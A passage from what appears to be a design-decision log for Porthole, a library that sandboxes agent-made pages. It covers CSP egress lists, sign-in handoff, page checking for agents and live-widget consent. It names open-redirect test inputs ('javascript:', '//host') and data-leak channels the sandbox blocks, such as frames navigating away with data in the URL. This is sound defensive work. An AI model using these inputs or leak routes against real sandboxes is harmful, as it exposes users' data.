4. **React ergonomics:** provider `scheme`, `theme` with `themeKey`, `cssVariableTheme(tokens)`,
   `nonce: "auto"`, `openLink`, `notify` (skin the copy notice), `renderConfirm(request, answer)`
   (the app draws the dialog; Porthole keeps the gates, the one-at-a-time queue and decline
   counting); content errors deduplicated per run; `useRunAgain()` for a "run again" button.
5. **The url-mode relay kit** (/server, /node): `upstreamHeaders.request/response` (the header
   rewrite `proxyTo` uses, on `Headers` or raw pairs, WebSockets too); `statusPage(…)` (P070's
   fallback included); `nodeHost`'s `appSocket` gets the request with Porthole's cookies removed;
   `content.forget({ scope?, subject? })` drops cached `authorize` answers.
6. **Viewer handoff for token-authenticated apps:** `POST handoff`, called by the signed-in app
   with its own token (`client.handoff()`), sets an `HttpOnly` cookie scoped to the authorize
   path holding a short-lived viewer key Porthole signs (never the app's token);
   `entry.handoff: { id(viewer), viewer(id) }` says who a viewer is and turns it back. `entry.spa: { route }` gives the
   default `signIn` for a single-page app, with `entryTarget(next)` as the open-redirect guard.
7. **If cheap:** `health.onServedChange(served)`, deduplicated; `log` also takes a
   `{ info, warn, error }` logger; `prefixedNames({ w: …, f: … })` for several prefixes; a
   `location` on a mount, used once before the locator (pre-located frames).

**Why.** Each item deletes code both apps (or every adopter with that need) wrote the same way,
and three of them already drift: Ferry's desktop CSP lacks the authorize route, its copied status
page lacks P070's fallback, and clean addresses are computed two ways.
**Rejected.** A framework-specific server adapter (Hono, Express): `routes` is a fetch handler
any of them mounts in one line.
**Decided in review:**
- The default prefix is `/porthole`, overridable (`createContentHost({ prefix })`), and `issue`
  moves under it (`POST /porthole/frames`), so one mount serves frames, authorize, meta and
  handoff, and an embedding CSP, a dev proxy or a desktop CSP each need one path. Apps move their
  old routes themselves (`issue(viewerOf)` and `authorize(viewerOf)` still exist for that).
- The handoff cookie lasts 10 minutes, refreshed whenever the app's page loads or regains focus
  (`portholeClient({ handoff: true })`, at most every 30 s); an expired one costs only a quiet
  trip through the app's sign-in route. The POST needs the app's own credential (`viewerOf` must
  name a viewer) and is refused from another origin (`Origin`, or `Sec-Fetch-Site` where there is
  no `Origin`), so no other site can set or clear it. The key is Porthole-signed (HMAC under the
  secret, apart from session keys), names the viewer's id and its expiry, and the cookie is
  `HttpOnly`, `SameSite=Lax`, scoped to the prefix path (`__Secure-` on https). It is no
  credential for the app's API, unlike the app's token stored in a cookie (which Ferry did), which
  would ride on every request to the app origin, for as long as the token lives.
- Item 7: `health.onServedChange` and logger adapters only.

**Measured.** The example app on the new routes and client passes the whole suite on three
engines; `PortholeView`, its fallback and `renderConfirm` run in the React spec.

## P073 · 2026-10-12 · The agent's side: check a page before people see it; tools with names and schemas · Accepted

**Decision.** Today an agent learns its page broke only after a person
looked (Ferry, at its next turn, at most 5 errors) or never (Raft). Porthole already has the
parts: the shell's error capture, the conformance harness's `launch` at a width and a scheme, and
a browser check behind every line of the manual. 0.3 exposes them:

1. **`lintContent(config, content): Finding[]`** (core, pure, any runtime): what can be told
   without running it, worded as the manual words it, each rule tied to the manual's limit id:
   over `maxBytes`; a document where a fragment is shown (or the reverse); `document.write`;
   nested frames and plugins; `navigator.clipboard` and `execCommand("copy")` (use `copyText`);
   `alert`/`confirm`/`prompt`; a `<form>` that submits; hosts outside egress in `src`, `href`,
   `fetch` and imports; an unpinned library (`@latest`, a range); `position: fixed` in a flow
   layout; `target=_blank` without `openLink`. `{ rule, severity, message, line? }`.
2. **`checkPage(options): Promise<CheckReport>`** (`@botiverse/porthole/check`): runs the content
   in the real sandbox (the harness, the production CSP) at each width and scheme (defaults from
   the config: the manual's phone and desktop widths, light and dark unless the config is
   unthemed), and reports per run: errors (thrown, rejected, "Blocked by the sandbox"), CSP
   blocks, failed loads, `console.error`/`warn`, the height and whether the limit clips it,
   horizontal overflow, optional screenshots; plus `lint`, `ok` and one agent-readable `text`.
   Drivers: `playwrightDriver(browser)` (Node), and `cdpDriver(session)` over any CDP session
   (Puppeteer's, or `@cloudflare/puppeteer`'s on Cloudflare Browser Rendering), so a Worker can
   check too. The harness ships as a string module, so no file system is needed.
3. **Tool definitions** (core): `showTool(config)`, `guideTool(config)`, `checkTool(config)`, each
   `{ name, description, inputSchema }` (JSON Schema; names from `guide.toolName` and
   `guideToolName`, the topics an enum of the built-in and the config's own); `answerGuide(config,
   args)` validates and answers; `guideChanges(from, to)`, the notice for the agent when a display
   kind flips between served and opaque (null when the manual doesn't change). An MCP server
   example in `examples/mcp/` wires show, guide and check.
4. **The manual's own examples pass the check:** a test runs `checkPage` on every
   `GUIDE_EXAMPLES` entry under every preset, at the manual's widths, in light and dark
   (OBJECTIVES criterion 5).

**Why.** It is the one change that improves what agents make rather than what hosts write, and
both apps asked for errors to reach the agent before a person does.
**Rejected.** Running content on the host's server without a browser (jsdom and the like): it
doesn't apply CSP, layout or the sandbox, so it would pass pages that break.
**Decided in review:**
- The show tool refuses by default (`admitContent`, `refuseOn: "error"`), but only on a narrow
  set of deterministic errors that would certainly fail or be cut: over the size limit, a whole
  document where a fragment goes when it can't be taken as its body, nested frames and plugins,
  `document.write`. Everything heuristic is a warning returned with the result. A host sets the
  policy (`refuseOn: "never"`). A refusal says exactly what to change, and to call the tool again.
- Contrast: later.
- `checkPage` must work where the host has no browser: an agent on a person's machine lints
  locally and sends the check to its server (or uses Playwright where installed); a Worker uses
  Browser Rendering through `cdpDriver`, with the check page's script imported
  (`@botiverse/porthole/check/page`). The report's text is short enough for an agent's context:
  each problem once, with where it happened, at most 8 (`maxProblems`), the rest counted.

**How it runs.** The check page (bundled from `src/check/page.ts`) is served at a fixed origin
the driver answers itself (`https://porthole-check.invalid`: the shell needs a real host origin),
mounts the content with `createHost` under its own CSP, opaque (a served config's content with the
same CSP; an MCP Apps view as a page with its egress), and puts a small script first in the
content that reports errors, rejections, CSP blocks, failed loads, `console.error`/`warn` and the
document's width to the page by `postMessage`. Height comes from the display's own resize events.

**Measured.** Every `GUIDE_EXAMPLES` entry passes under the inline, artifact, whole-page viewer
and MCP Apps presets at the manual's widths in light and dark, on three engines
(`leak/check.spec.ts`); a broken widget is told each problem once; the CDP driver runs on
Chromium.

## P074 · 2026-10-12 · 0.3.1: sign-in behind a proxy, pages checked as they run, and what 0.3.0's adopters had to guess · Accepted

**Decision.** 0.3.1 fixes what Ferry's and Raft Artifacts' adoptions of 0.3.0 and a second cold
adoption (from the package alone) hit. Additions only.
1. **Sign-in comes back to the app as it is reached.** `signIn`'s `returnTo` and `entry.spa`'s
   `next` are `authorizeUrl` (by default `<first app origin>/porthole/authorize`) with the
   request's query, its state. Before, they were the request's own URL, which behind a TLS edge
   (`http://`) or a dev proxy (`localhost:5173`, a rewritten Host) names an origin that isn't the
   app's, so `entryTarget` refused it and the person stayed on the sign-in.
2. **`renderConfirm` gets `redirect()`** beside `accept` and `decline`: the call answers
   `"redirected"` (the core's existing answer for "the person took it elsewhere": edited the
   prompt first). It doesn't go, and neither counts toward muting the display nor resets the
   count. `ConfirmActions` is exported.
3. **`nodeServer`'s `content` may be a function** giving the host once it exists (null until
   then): a host whose content domain names the port `listen(0)` chose. Until it gives one, every
   request and upgrade is the app's; the host is started once, when first given while listening,
   and closed with the server.
4. **A served config is checked served.** `checkPage` ran every config opaque, so for a served
   page it reported what people never see (`document.cookie` throwing in an opaque frame) and
   missed what they do (the CSP block the throw stopped short of). Now, where the driver can serve
   (`CheckSession.serve`, both shipped drivers), the check runs Porthole's own `createServer`
   in process (a random secret; the check page, `https://porthole-check.invalid`, its only host
   origin), and the driver answers a reserved content domain (`*.porthole-check-content.invalid`)
   from it, so the content gets an origin of its own, the served CSP in headers, the shell,
   storage and cookies; each run a new origin. Nothing reaches the app's server or the network
   for those names. Opaque configs, MCP Apps views and drivers without `serve` run opaque as
   before. **One numbering:** each inline script is named (`//# sourceURL=porthole-script-<n>`)
   and its first line recorded, so a runtime error's line is the content's own line, as lint
   numbers it (it was the line within the script).
5. **Conformance says why it skipped:** `@botiverse/porthole/conformance/reporter`, beside the
   list reporter, prints each skipped case's reason after the run (an inapplicable probe names the
   page's directive). The example config uses it; ADOPTING's snippet has it and `fullyParallel`.
6. **A missing secret is named:** `createContentHost` without one throws "needs a secret: at
   least 32 random bytes (set PORTHOLE_SECRET; npx porthole secret makes one)" (it threw a
   `TypeError` from inside the HMAC); a short one says the same. Like any setting it refuses, it
   is a lasting "misconfigured" instead under the health gate's fallback (P066), and
   `contentHostFor` answers its 503 with the text. Content off (`domain: ""`) needs no secret.
7. **The examples follow the recommended path:** Node on `nodeServer`, Workers on
   `contentHostFor`; `examples/app.mjs` gives the host's options and a handler that takes the
   host. ADOPTING says when the other path is right: `nodeHost` for an app that keeps its own
   server, `createContentHost` at module scope for settings fixed at build time.
8. **ADOPTING says how a page without a bundler loads Porthole:** the package's `dist/` served at
   a path, an import map with the page's nonce, and the display kinds served as a module made
   from the same object the server's `defineDisplays` gets.
9. **`entryTarget(next, authorizeUrl, { app: true })`** also takes a path or address on the app's
   own origin (one leading slash, no backslash, `http(s)` only, the origin checked once resolved),
   returned absolute: one open-redirect guard for a sign-in that goes back to a page or to a
   frame's content. Without the option it is the authorize route only, as before. ADOPTING and
   the doc comment state the default authorize URL.

10. **Configs that declare host functions can be checked (#8).** The check page mounted with no
    handlers, so `mount` threw "No handler for the declared capabilities" before content ran,
    and `checkTool` on a widget config with `sendPrompt` couldn't run at all. Now the check page
    answers every declared host function as a host that declines (its `confirm` says no; each
    handler answers no: `false`, nothing, or a refused tool call or read) and reports each call
    the host sees (`run.calls`): one a host's gates refuse whatever the person says (no click, bad
    arguments, not offered, too often) is a problem; one a person or host may decline is a note.
    A global the shell refuses itself (`sendPrompt` with no click) rejects in the content, which
    the check reports as the error it is. The manual's examples are now checked under presets
    that declare every host function too, opaque, served and MCP Apps.

From Raft Artifacts' adoption of 0.3.0 (its workarounds grew from 14 lines to 34 for these):

11. **`entry.pathOf` may be async** (`Awaitable`, given the request too): a clean path that needs a
    lookup (`/` for a page's current version) comes from the database. Where it fails, the frame
    is issued without a link rather than refused. `link`, `usePortholeLink` and `openInTab` were
    async already.
12. **The runner's `contentSource` may be a function**, asked when a case needs a config: the
    test server's port isn't known when the spec file loads.
13. **`conformanceProjects(devices, { use, launchOptions })`**: `use` adds to every project's;
    `launchOptions` per engine (a system Chromium's `executablePath` and `args`, where Playwright
    has no build: arm64 Linux) merges with Porthole's own, Firefox's preferences with the ones its
    probes need.
14. **`PortholeView` renders on the server** what the client's meta says: the frame's placeholder
    or the fallback, from `portholeClient({ meta })`. Its server snapshot was null, so an SSR'd
    page (and its tests) had nothing until hydration.
15. **`CdpSession` is documented as the least the driver uses**, and a type test holds that
    Playwright's `CDPSession` and Puppeteer's (as it declares itself, generic over the protocol)
    are taken with no cast. Checked against Raft's own `@cloudflare/puppeteer` and TypeScript
    5.9 settings, 0.3.0's type took both already: its cast can simply go.

From Ferry, after 0.3.0:

16. **`portholeClient`'s functions are declared `this: void`**, so they pass bare
    (`useSyncExternalStore(porthole.subscribe, porthole.meta)`) under type-aware lint's
    `unbound-method`, and none reads `this` (`openInTab` called `this.link`). Method syntax with
    `this: void` rather than function properties keeps `PortholeClient<"a" | "b">` assignable to
    `PortholeClient` (the provider's), as methods' parameters are.
17. **No content domain is a host with `domain: null`**, the supported setup for a self-hosted app
    without one: no secret needed, and `/porthole/meta` answers `{ served: false }`, so pages show
    opaque rather than pending. ADOPTING says so.
18. **A provider's scheme flip or new `themeKey` re-themes its frames in place (#9).** The
    provider's context value is renewed with its scheme, theme and themeKey, and two effects were
    keyed on it: `PortholeFrame`'s registry effect (whose cleanup let the frame go, so it was made
    again) and the mount effect. Every display was destroyed and made again: widgets lost their
    state, url-mode previews reloaded. Both now depend only on the provider's stable parts (the
    registry, heights, handlers, confirm, locator, nonce, hostInfo by value), and read the scheme
    and theme when used; flips go through `setTheme`, a new themeKey through `refreshTheme`, and a
    new theme function (tokens passed inline) through `refreshTheme` where its values changed.

**Risks.**
- Item 9 widens what a guard accepts, on request. Bounded by `test/kit03.test.ts`: `//host`,
  `/\host`, a tab inside the slashes, `\\host`, another scheme, a look-alike host, `javascript:`
  and `data:` are all null.
- Item 3 sends every request to the app until the host exists, the content domain's included.
  Nothing names that domain before the host does (its port is the one just chosen); an app whose
  DNS already points the content domain at it makes the host before it listens.
- Item 1 trusts `authorizeUrl`, which the app sets (or its first app origin); the request can no
  longer choose where sign-in comes back to, which is narrower than before.

**Why.** Each item was a workaround or a wrong guess: Ferry's sign-in stayed put behind its dev
proxy and a TLS edge; an app's own dialog couldn't answer "edit first" without a decline that
counts; an app that makes its host after its server starts had to drop to `nodeHost`; an agent told
to fix line 6 of a served page's runtime error edited the wrong line, for an error people never see;
`[1.connect]` showed as a bare "-"; a forgotten secret crashed inside the HMAC; Ferry's widget
config couldn't be checked at all (#8); the cold adopter had to choose between the guide's path and
the examples', read `examples/app.mjs` to load the browser modules, and read `client.js` to learn
`entryTarget` refused `/`; Raft Artifacts' workarounds for items 11 to 15 had grown to 34 lines;
Ferry's type-aware lint refused the client's functions passed bare, it made no host at all without a
content domain, leaving displays pending, and every theme flip made its displays again (#9).
**Measured.** `test/kit03.test.ts` (a proxied authorize request, the SPA `next`, the lazy
`nodeServer`, the secret, `entryTarget`, an async `pathOf`, the client's functions taken bare and
linted, no content domain); the prod-shape profile signs in through its TLS edge with the kit app
reached as `http` behind it (failing before item 1); `leak/react.spec.ts` (four redirects, never
muted, no prompt sent); `leak/check.spec.ts` (a served page: no cookie error, the connect block
reported, errors on their file lines, on both drivers; every host function declared: the manual's
examples pass, and a widget's calls on load are answered and reported, opaque and served);
`test/check.test.ts` (the calls' words, the CDP session types); `test/conformance-options.test.ts`;
`test/react-ssr.test.ts` (failing before item 14); `leak/react.spec.ts`'s flips of the provider's
scheme and themeKey keep each frame element, its window and its page, opaque, served and url
(failing before item 18); the examples' unit tests and their conformance run on three engines.
**Revisit when** a driver that can't intercept requests needs served checks (it would need a
real content domain).

## P075 · 2026-10-12 · Every entry point bundles whole: no file looked up beside a module · Accepted

**Decision.** `/check` loaded its check page's script at run time from a path computed beside its
module (`new URL("./page-source.js", import.meta.url)`, then `import()` of it), and `/conformance`
read its harness the same way (`readFile(new URL("./harness.js", import.meta.url))`, falling back
to `import("esbuild")`). A bundle has no files beside its modules: Ferry's CLI, one executable
built by rolldown for Node SEA, refuses such loads at build time, and its 0.1.85 release failed
on `/check`; a Worker's bundle would fail where the path runs. 0.3.2:
1. **Both scripts are modules imported statically**: `check/page-source` and
   `conformance/harness-source`, which from the sources build the script with esbuild (Porthole's
   own development dependency), and which the build replaces with a module exporting the built
   script as a string and nothing else. `checkPage`'s `page` option stays, and is no longer
   needed anywhere.
2. **`test:bundle`** bundles every published entry point from the build, with rolldown (for Node,
   one file, dynamic imports inlined) and with esbuild for Workers, lists every load left for run
   time as Ferry's build does (an `import()` of anything but a literal builtin, `require`,
   `createRequire`, the module's own location), and fails on any not reviewed in the script; then
   it imports each bundle from a directory with nothing else in it, and checks a page in Chromium
   from the `/check` bundle with no `page` given. CI and the release workflow run it after the
   build: a package that fails it is never published. Run on 0.3.1's build it fails, naming
   `/check`'s and `/conformance`'s loads.
3. **The one reviewed load:** `/conformance`'s MCP probes look for the optional official App SDK
   where the suite runs (`createRequire(import.meta.url).resolve(...)`), inside a `try`: without it
   they say so and don't run. The runner runs under Playwright, from `node_modules`.
4. The build empties `dist/` first, so no file of an earlier build ships.

**Cost.** Importing `/check` loads the check page's script (about 145 KB) with it; importing
`/conformance` its harness (about 140 KB). Both were loaded on first use before.
**Why.** An entry point that works only beside its own files isn't a library a bundler can take,
and the failure shows only where the path runs.
**Revisit when** a bundler needs code split into chunks of its own (none does yet).

## P076 · 2026-10-12 · A confirmation names the instance; a content host starts once · Accepted

**Decision.** From Ferry, #10. 0.3.3, additive:
1. **`ConfirmRequest.display` carries the frame's `instance`** where the display is served
   (`ConfirmDisplay`: `id`, `title`, `instance?`), in the core's `confirm` and React's
   `renderConfirm`. A host words its dialog from its own records (Ferry: the transcript the
   instance belongs to) without keeping an index from display ids to them (28 lines in Ferry). The
   instance is the host's own, as it gave it to `mount`: nothing the content chose.
2. **`ContentHost.start()` runs once**: a started host ignores it until `close`, so the app and
   `nodeServer` may both start it (before, each start ran a check, and the second came at the first
   request). **`nodeServer` asks a lazily given host right after the server's `listen` callbacks**
   (a host made in one, with the port it got, starts then), and again at each request until it
   gives one. ADOPTING says who starts it.

**Why.** Each was a workaround in Ferry: the side index, and starting the host itself while
`nodeServer` started it again.
**Measured.** `leak/react.spec.ts` (`renderConfirm` names the served frame's instance, and none
for an opaque one); `test/kit03.test.ts` (a host made in the `listen` callback is checked without a
request, once, however often it is started).

## P077 · 2026-10-12 · A confirmation names the host's instance in opaque frames too · Accepted

**Decision.** P076 gave `ConfirmRequest.display` the instance only where the frame is served,
because `PortholeView` handed the instance to its frame only then. The instance is the host's own
value in both modes: Ferry passes `instance={widgetInstance(sessionId)}` to `PortholeView`
whether its frame ends up served or opaque (the content domain down, absent on a self-hosted
server, the first seconds before the probe). 0.3.4: `PortholeView` gives its frame the instance
in both modes, and an opaque mount's `instance` (`MountOptions`, `PortholeFrame`) is documented
as the host's own name for what it shows, given back in its confirmations only.

**Never sent to the frame.** An opaque frame's document is the shell built from the config, with
no instance in it; the instance is used to locate only a served frame, and the bridge's display
(where confirmations get it) stays on the host's side. A served frame already knows its scope:
its origin is named from it.
**Measured.** `leak/react.spec.ts`: `renderConfirm` names the instance the host gave, served and
opaque (failing on 0.3.3 for opaque); for an opaque frame, the instance is in none of the frame's
attributes, its document, its address or name, nor any message its page heard.

## P078 · 2026-10-13 · LIBRARY_CDNS adds Tailwind's, jQuery's and Plotly's own CDNs, for scripts only · Accepted

**Decision.** `LIBRARY_CDNS.script` adds `https://cdn.tailwindcss.com` (Tailwind's Play CDN),
`https://code.jquery.com` and `https://cdn.plot.ly` (#11). Scripts only: none of them is in
`style`, `img`, `font` or `connect`. They are the class P048 opened: a library's own CDN, serving
versioned static files, whose access logs a content author can't read. Agent-made pages load them
often (Claude's artifacts allow them too), and one list serves every host, so the manual reads
the same everywhere: Raft's HTML attachment previews and Artifacts, and Ferry. Raft Artifacts'
own list of these hosts (`PAGE_SCRIPT_HOSTS`) can go.

**Existing hosts widen on upgrade.** Every host that passes `LIBRARY_CDNS` (Ferry's widgets, Raft
Artifacts) gets the three when it takes 0.4.0, with no change of its own. That is acceptable:
- The risk is P048's, unchanged in kind. Code the host doesn't control runs in the frame, still
  in the sandbox and under egress. A requested path is a narrow channel out whose reader is the
  CDN's operator. These hosts serve scripts and nothing else, so no data comes back from them.
- A host that passes `LIBRARY_CDNS` has chosen "read-only public library CDNs", and these are
  that.
- A host that wants the old list writes it out: `egress: { ...LIBRARY_CDNS, script: [its four] }`.
- The minor version (0.4.0) says a preset's list widened.

**The manual** names the three in its Network line, as it names every origin it opens, and gives
each a line under Libraries with a pinned URL: Tailwind 3.4.17, jQuery 3.7.1, Plotly 3.4.0.
- **Plotly's maps** (scattergeo, choropleth) fetch their shapes (topojson) from `cdn.plot.ly` as
  they draw, which `connect-src` closes. The manual gives them the copy on jsDelivr, whose data
  `LIBRARY_CDNS` opens: `Plotly.newPlot(box, data, layout, { topojsonURL:
  "https://cdn.jsdelivr.net/npm/plotly.js@3.4.0/dist/topojson/" })`. That copy is byte for byte
  what `cdn.plot.ly/un/` serves to Plotly 4.1 today (checked). Where jsDelivr's data isn't open,
  the manual says the maps don't draw. Opening `connect` to `cdn.plot.ly` would be a decision of
  its own.
- **Tailwind's Play CDN** builds its CSS as the page runs: it injects a `<style>`
  (`style-src 'unsafe-inline'`, which every preset has) and needs nothing the CSP closes, so the
  CSP doesn't change. Its console warning about production is expected, and the manual says so.
- **`lintContent`** asks for a version in the path from these hosts: Tailwind's bare URL
  redirects to its latest, and `jquery-latest` and `plotly-latest` are moving names.

**Verified** against the real CDNs (`scripts/verify-libraries.ts`, 2026-10-13): the manual's own
lines (Tailwind styling an element, jQuery running, a Plotly map drawing its land from the
jsDelivr copy) under the inline widget, artifact (opaque and served) and MCP Apps presets, on
Chromium, WebKit and Firefox: 45 of 45. Without `topojsonURL`, the map fails, and `checkPage`
reports the `connect-src` block of `cdn.plot.ly/un/world_110m.json`.
**Tested.** `leak/cdn.spec.ts` (routed, three engines): a script loads from each of the three, and a
stylesheet, an image and a fetch never reach them, opaque and served. `test/policy.test.ts`: the
hosts are in `script-src` only. `test/check.test.ts`: the manual's lines and the lint.
**Also in 0.4.0: nobody clicks in a check.** Running the suite on Firefox showed that
`checkPage`'s own evaluations in the page count as a gesture there, so a call on load that needs a
click (`downloadFile`, and `sendPrompt` where the shell let it through) reached the host as if
clicked, and was reported as a note instead of the refusal people's browsers give. The check page
now mounts with a platform that reports no user activation: a call on load that needs a click is
refused, and reported as a problem, on every engine (`leak/check.spec.ts`).
**Revisit when** a host needs one of them for anything but scripts, or Raft's trace of blocked
loads (its follow-up) proposes more hosts, such as mirrors reachable from mainland China.


## P079 · 2026-10-15 · Live widgets: no network of their own, Porthole's libraries on their origin, the host's data behind the viewer's consent, and frames that never navigate away · Accepted; amended by P084, P094, P103

## P079 · 2026-10-15 · Live widgets: no network of their own, Porthole's libraries on their origin, the host's data behind the viewer's consent, and frames that never navigate away · Accepted; amended by P084, P094

**Decision.** Content that shows its host's data, current, read as the person viewing it (a
dashboard tile, a kept widget) gets a preset of its own and the mechanisms it needs. 0.5.0.
- **`presets.liveWidget(options)`**: an inline widget whose egress stays closed. Its options are
  a widget's less `egress` (a JavaScript caller passing one gets a `ConfigError`): no option opens
  its network. It declares `readData` and `subscribeData`, each gated `consent` and a rate (120 and
  60 a minute). In domain isolation it sets `egress.libraries`. A host adds what any widget may
  have (a link, a copy button) or changes the data capabilities' gates, as for any capability.
- **Porthole's libraries (`egress.libraries`)**: Chart.js 4.5.1 and D3 7.9.0
  (`VENDORED_LIBRARIES`), copied byte for byte from their npm packages (exact devDependencies, so
  the lockfile fixes the bytes) into a generated module (`scripts/vendor-libraries.ts`; P075: no
  file beside a module), with their licenses (MIT, ISC). `/server` serves them on every content
  origin at `/__porthole/lib/<name>@<version>/<file>` (the jsDelivr layout agents know), inside
  its reserved prefix: no ticket or cookie, `cache-control: immutable`, `nosniff`,
  `cross-origin-resource-policy: same-site`, GET and HEAD only, and nothing else under the path.
  A released path keeps its bytes; a new version is a new path beside it. The frame's CSP gets
  `script-src <content origin>/__porthole/lib/` per content origin: path-limited, so P022 holds
  (no `'self'`: nothing else served on the origin runs as a script). Domain isolation only; the
  manual gives a `<script>` line for each, and the chart topic says they are there.
- **The `consent` gate**: the host's `consent(request)` (`HostOptions.consent`, React's
  `PortholeProvider`/`PortholeFrame` `consent`) is asked once per display before its first
  consent-gated call, the request being that call; Porthole keeps the answer for the display's life
  (`onceConsent`, across its frames); the host remembers it where it likes (per viewer, per widget).
  A no refuses every such call (`denied`) and no handler runs; no `consent` function refuses them
  (`no-consent`, fail closed); a consent function that throws is a no for that call and is asked
  again at the next. It comes after the rate and gesture gates and before `confirm`.
- **`subscribeData`** speaks MCP's own subscriptions, which MCP Apps doesn't list: the view is the
  host's MCP client, as it is for `resources/read`. `resources/subscribe` and
  `resources/unsubscribe` with `{ uri }`, and the host's `notifications/resources/updated` with
  `{ uri }`, after which the view reads it again. The host offers it as MCP does,
  `hostCapabilities.serverResources: { subscribe: true }` (the official App SDK's schema keeps the
  field open, so its views still connect). The handler gets `changed(result?)` and an `AbortSignal`
  that ends with the subscription, the frame or the display; a `result` passed to `changed` answers
  the content's next read without the read handler. One subscription per URI per frame;
  unsubscribing is never gated.
- **The host's cache (`HostOptions.cached`, `DataCache`)**: a read of a resource the content
  subscribes to is answered at once from it, after the gates, marked
  `_meta["porthole/stale"]: true` (`STALE_META`); the fresh read follows in the background, is kept
  for the content's next read, and is announced as an update. A read of an unsubscribed resource
  never gets the cache: no update would follow it.
- **Shell globals**: `readData(uri)` (the first content's value: JSON parsed when its MIME type says
  JSON, else its text) and `subscribeData(uri, onData, onError)` (onData(value, { stale, uri }) now
  and at every change; a read at a time, one more if it changed meanwhile; one subscription per URI
  however many follow it; returns a stop function).
- **No navigation to another document, in every shell**: the shell cancels each navigation the
  frame starts to another document (the Navigation API's `navigate` event, read through the
  platform's own getters kept at document start, its listener the first), before any request. It
  works where the frame has an origin of its own (served: domain isolation, MCP Apps proxies),
  which is where the page's `frame-src` must let frames in. An opaque frame gets no navigate
  events (the spec disables them for opaque origins; measured on Chromium: `navigation` is there,
  with no entries, and `location.href` goes on), so there `frame-src` stays the wall (P033).
  Same-document ones (an anchor) and reloads (the same address, on the frame's own origin) go on.
  Not only for live widgets: it is cheap and breaks nothing a shell's content did on purpose (links
  already open outside through `openLink`, P030; a page that reloads itself still does).

**Why.**
- A widget that reads the viewer's data must have no way out but its host: Claude's dashboards
  take the same rule (no fetch, no external scripts; libraries from the host). The default egress
  is already closed (P022); what a live widget adds is that no option can open it, and libraries
  that don't need a CDN, whose request paths are a channel out (P048).
- Two leaks Ferry measured in its own widget shell (2026-10-11): WebRTC gathering candidates (here
  since P006: `webrtc 'block'` and the shell's removal, probe `3.webrtc`, a child frame can't get the
  constructors: `4.*`), and a frame navigating itself away with data in the URL. Porthole's wall
  for the second is the embedding page's `frame-src` (P006, P033), but a page that frames served
  content must allow the content origins, so **a served frame could navigate itself to another
  content origin, with data in the URL** (measured on Chromium 153, WebKit 26.6 and Firefox 155:
  under the `navigate-guard` negative control, every one of `leak/served/live.spec.ts`' sibling
  navigations reaches the harness's server, the display restarting each time; with the guard, none
  does). On a host whose content origins include
  a url-mode app relayed to someone's machine (a dev server's preview), that is a way out. The
  guard closes it in the frame, where it starts.
- Consent is the host's policy (PRINCIPLE 8), its gate is mechanism (PRINCIPLE 4): one answer per
  display, asked lazily, so a widget that never reads data never asks.

**Rejected.**
- A config field (`network: "none"`) or a flag on `inlineWidget`: a preset is the knob-free path
  (PRINCIPLE 8), the CSP needs nothing new, and the guarantee is that no option opens egress.
- `consent` among `readData`'s default gates: it would refuse every call of hosts that declare
  `readData` today (MCP Apps views proxying to a server). The live widget preset has it.
- Libraries for opaque live widgets from the host app's own origin: a `srcdoc` frame inherits the
  embedding page's policy (nonce pages refuse them, P054), and it adds a second origin to name.
  Opaque live widgets get no libraries; the manual says so.
- A third library. Plotly and ECharts are 1–3 MB; Mermaid draws diagrams, not data; a Markdown
  renderer would turn the host's data into HTML in a frame that holds the viewer's data (injection);
  a Chart.js date adapter is for time axes D3 already covers.
- Data inside `notifications/resources/updated`: MCP's notification carries the URI only; the kept
  fresh result gives the same one round trip and keeps the wire standard.
- Serving the libraries only to configs that set `egress.libraries`: the files are public, fixed
  and same-site only; a server that knows which config a request is for would need a ticket.

**Residual, documented (ADOPTING § Live widgets).**
- A frame can `postMessage` any frame on its page (`top.frames[i]`), and nothing in it can stop
  that. A live widget on a page with frames that reach the network (a url-mode app, an `anyHttps`
  display) can hand them what it read. Hosts keep live widgets off such pages.
- An opaque frame on a page that also frames content origins (one `frame-src` for every kind) can
  navigate itself to them: the guard has no events there. Show live widgets served, or keep opaque
  ones on pages whose `frame-src` is `'none'` (no content domain: `defineDisplays` gives every kind
  one or the other).
- An engine without the Navigation API falls back to `frame-src`: an outside site stays shut, other
  content origins don't.
- A clean address opened as a tab has no host, so no data.
- Upstream: MCP Apps lists no resource subscriptions; to propose `serverResources.subscribe` and
  the three methods to the spec (ext-apps), with this entry as the evidence.

**Tested.** `test/live-data.test.ts` (the preset, its CSP, validation; consent: once, a no kept,
fail closed, a throw asked again, invalid calls before consent, rates; MCP's subscribe, update,
read again, a pushed result, unsubscribe, close, refusal, the cache stale then fresh, only after
consent, only when subscribed); `test/libraries.test.ts` (the module is npm's bytes, pinned, with
licenses; served without a ticket, immutable, nothing else under the path); `test/agreement.test.ts`
(two live widget cases: the libraries taught exactly where the CSP loads them; consent's words
exactly where the gate is); `leak/served/live.spec.ts` (a served live widget on a page with
Porthole's embedder CSP: fetch, no-cors fetch, XHR, beacon, WebSocket, EventSource, an image, a CSS
image, a stylesheet and an external script reach no oracle (no request, no connection); no RTC
constructor, no peer, no STUN at a UDP oracle, no child frame; `location`, `replace`,
`open(…, "_self")` and `navigation.navigate` to another content origin and to an outside site send
no request (the document is kept, or the display started again); Chart.js and D3 load and draw; data read and followed, consent
asked once; the cache first, stale, then fresh; a viewer's no refuses both), passing on
Chromium, WebKit and Firefox. Negative control: `navigate-guard` (also applied to the served
harness's documents) → the four navigation cases on all three engines (each sibling navigation
reaches the harness's server). Measured on WebKit: `navigation.navigate()` to a site the page's
`frame-src` blocks fires no navigate event (the block comes first), and WebKit then replaces the
frame's document, so the display is started again (P031); nothing reaches the site, and the case
accepts either outcome, as the opaque probes do. The opaque probes `5.*` keep failing under
`embedder-csp` with the guard in place (measured, Chromium): their wall is the page's `frame-src`.
**Revisit when** MCP Apps specifies subscriptions (follow it), an engine Porthole supports lacks the
Navigation API, a host needs libraries in opaque frames, or agents' live widgets reach for a library
the two don't cover.

## P080 · 2026-10-15 · The host hears a navigation the shell stopped; a host may refuse all data without handlers; a refusal tells content why · Accepted; codes amended by P087

From Ferry's adoption of 0.5.0's live widgets (#12, #13, #14). 0.5.1, additive but for the text of
a refused data call's error (below).

**Decision.**
- **A navigation the shell stopped is an error report (#12).** When the navigate guard (P079)
  cancels a navigation, the shell sends Porthole's own notification `porthole/navigation-blocked`
  with `{ url }` (`NAVIGATION_BLOCKED_METHOD`), where the config declares `reportError` and within
  its reports (`limits.maxErrorReports` a run, the capability's rate). Both adapters carry it into
  `reportError`; the shell sends it even where the content speaks for itself (an MCP Apps view).
  The host gets `navigationBlocked: { url }` (React `onNavigationBlocked`), the address whole, and a
